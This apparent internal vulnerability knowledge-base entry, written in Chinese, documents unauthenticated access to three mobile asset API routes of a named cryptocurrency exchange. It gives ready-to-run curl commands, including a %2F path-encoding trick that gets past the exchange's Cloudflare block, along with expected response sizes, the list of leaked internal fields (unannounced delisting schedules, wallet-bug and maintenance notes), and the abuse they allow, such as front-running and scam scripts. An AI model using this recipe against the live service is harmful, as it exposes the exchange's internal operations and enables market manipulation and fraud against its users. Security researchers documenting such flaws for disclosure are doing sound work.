# nonkyc.io /api/v2/mobile%2Fasset/{list,listdelist,listnew} 未授权回吐内部资产运营数据

## 适用面
nonkyc 的 Fastify 部署：`api.nonkyc.io`、`ws.nonkyc.io`、`mobileapi.nonkyc.io`（三台同代码路径、同一内部数据面，
返回体积与 id 集合逐字节一致，仅 marketcapNumber/usdValue 浮动）。
与 `KB nonkyc-fastify-api-v2-asset-internal-doc-unauth`（`/api/v2/asset/{getlist,getbyticker,getbyid}`，382 项、77+ 字段）
是**同一内部数据面的两批出口**：本条的 mobile 命名空间字段更窄（23–25 个顶层键），但包含 getlist 家族之外
的「已下架资产全集 + 下架排期」视图，且**绕过了 App 级签名中间件**。
通用化：任何交易所把 model 原样 JSON 化的移动端 asset 列表动作（`mobile/asset/list*`），都可套用本节判据。

## 前置条件
- 目标 443 可达；**零账号 / 零 Cookie / 零 Token / 零 Cookie / 零 X-API-KEY / 零 HMAC 签名**。
- **字面路径必须写成 `%2F` 形态**：`/api/v2/mobile/asset/list` 被 Cloudflare 自定义路径规则挡成 403 品牌页；
  `/api/v2/mobile%2Fasset%2Flist` 才能进 Fastify handler（curl 加 `--path-as-is` 更稳）。
- 执行机有系统代理/TUN 时必须 `curl --noproxy '*'` 直连，否则响应可能被代答/改写 → 假阴性。
- 串行请求，start-to-start ≥ 2s。

## 请求

```bash
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36'
H=https://api.nonkyc.io

# 0) 路由标定（证明主机/前缀可达，且 404 是真空而非 CF 误拦）
curl -sS --noproxy '*' -A "$UA" -o /dev/null -w 'time   %{http_code} %{size_download}\n' "$H/api/v2/time"
curl -sS --noproxy '*' -A "$UA" -o /dev/null -w 'random %{http_code} %{size_download}\n' "$H/api/v2/zz_probe_$RANDOM"
curl -sS --noproxy '*' -A "$UA" -o /dev/null -w 'market %{http_code} %{size_download}\n' "$H/api/v2/market%2Flist"
# 期望：200 28B / 404 0B / 200 ~12.6KB

# 1) 全量在架资产 + 内部运营字段（关键判据）
curl -sS --noproxy '*' --path-as-is -A "$UA" \
  "$H/api/v2/mobile%2Fasset%2Flist" -o list.json -w 'list %{http_code} %{size_download}\n'
# 期望：200 / ~250936B / JSON 数组 262 条

# 2) 已下架资产全集（信息量最大）
curl -sS --noproxy '*' --path-as-is -A "$UA" \
  "$H/api/v2/mobile%2Fasset%2Flistdelist" -o dl.json -w 'delist %{http_code} %{size_download}\n'
# 期望：200 / ~180229B / 174 条，每条都带 delistStartAt/delistEndAt

# 3) 新上架视图
curl -sS --noproxy '*' --path-as-is -A "$UA" \
  "$H/api/v2/mobile%2Fasset%2Flistnew" -o new.json -w 'new %{http_code} %{size_download}\n'
# 期望：200 / ~6378B / 7 条

# 4) 三主机同代码路径横向（判等按 id 集合，不按体积）
for h in api ws mobileapi; do
  curl -sS --noproxy '*' --path-as-is -A "$UA" \
    "https://$h.nonkyc.io/api/v2/mobile%2Fasset%2Flist" -o "$h.list.json" \
    -w "$h %{http_code} %{size_download}\n"
done
python3 - <<'PY'
import json
s={h:{a["id"] for a in json.load(open(h+".list.json"))} for h in ("api","ws","mobileapi")}
print({k:len(v) for k,v in s.items()}, "same=", len({frozenset(v) for v in s.values()})==1)
PY

# 5) 公开脱敏视图对照（证明超出公开面）
curl -sS --noproxy '*' -A "$UA" "https://nonkyc.io/api/v2/asset/list"     -o pub.json -w 'pub %{http_code} %{size_download}\n'
curl -sS --noproxy '*' -A "$UA" "https://nonkyc.io/api/v2/asset/listdelist" -o pubdl.json -w 'pubdl %{http_code} %{size_download}\n'
# 期望：pub 为 Sails 分页对象 {results:[...20],count,total...}，每项仅 7 字段
#       pubdl count=total=5、每项 10 字段  →  174 vs 5 条
```

## 判据（看字段集，不看状态码）
响应元素里出现任一内部字段即成立（`list` 实测顶层键）：
`id`、`maintenanceNotes`、`isMaintenance`、`delistingNotes`、`isDelisting`、`isDelistCheck`、`delistCheckNotes`、
`depositNotes`、`depositActive`、`withdrawalNotes`、`withdrawalActive`、`withdrawalPayid`、`withdrawalPayidRequired`、
`usdValue`、`marketcapNumber`、`socials`、`website`、`coinGecko`、`coinMarketCap`。
`listdelist` 额外有 `createdAt`、`delistStartAt`/`delistStartsAt`、`delistEndAt`/`delistEndsAt`、`isActive`。
`listnew` 额外有 `listedAt`。
对照：公开 `nonkyc.io/api/v2/asset/list` 单条仅 `circulation/imageUUID/links/marketcap/name/ticker/usdPrice`（7 字段），
公开下架页只有 5 条 —— 字段与记录数双双远小于本端点，即「超出公开面」的直接证据。

实测非空计数（本次）：`list` 262 条中 maintenanceNotes 22 / delistingNotes 10 / depositNotes 28 / withdrawalNotes 38，
isMaintenance=true 2，isDelisting=true 6，depositActive=false 22，withdrawalActive=false 7；
`listdelist` 174 条中 delistingNotes 172 / depositNotes 173 / withdrawalNotes 170 / maintenanceNotes 76，
isDelisting=true 18，isActive=false 168，delistStartAt/delistEndAt 174 条全有。

## 影响面
- 未公告的资产下架计划与原因（174 条「已下架」中 169 条不在公开下架页），可被用于抢跑/做空/客服诈骗话术。
- 充值/提现通道开关（`depositActive`/`withdrawalActive=false`）暴露「某币当前不能提」的运营实况。
- 内部维护备注/钱包故障备注（如某币 "Wallet bug that could be manipulated to immediately send funds back"、
  "Reindex"、"No longer supported"），属风控/运营内部信息。
- 回包**不含用户 PII、不含钱包私钥**（`0x` 地址为第三方行情链接），故按 info-expose / medium 定级。

## 边界（已实测，不要再往下推）
- 参数有强校验：`?limit=1000000`、`?offset=-1&limit=999999999999999999999` 均
  400 146B `{"error":{"code":4000,"message":"Invalid 'limit' parameter", ..., "must be a positive integer between 1 and 3000"}}`
  → 无分页放大、无超长值注入面。
- 本条只覆盖**匿名读取**，不含写入/修改资产。
- 同命名空间其他动作匿名调用返回 401（14B/49B），说明只有这三条路由漏掉了签名中间件，别把整个 `/mobile/*` 当未授权面。

## 失败原因排查
| 现象 | 判断 |
|---|---|
| 403 + 8KB 级 HTML 品牌页 | 用了字面 `/api/v2/mobile/asset/list`，必须换 `%2F` 形态 + `--path-as-is` |
| 404 + 0B | vhost 打错或该路由已下架/改名；先用 `/api/v2/time` 与 `%2Fmarket%2Flist` 校准 |
| 200 但字段少 / 体积小 | 已做字段级脱敏，不能定级 info-expose |
| 401 14B/49B | 打到了受签名中间件保护的其他 mobile 动作，不是本条三条路由 |
| 各主机体积/数值不同 | 价格、市值随刷新浮动属正常，按 `id` 集合判等 |

## 与既有条目的关系
`KB nonkyc-fastify-api-v2-asset-internal-doc-unauth`（`/api/v2/asset/{getlist,getbyticker,getbyid}`）是同族另一批出口。
两者**修复不收敛**：只封 getlist 系列，mobile asset 三条仍匿名可读；反之亦然。评估时应按「同一内部数据面的全部出口」合并计影响。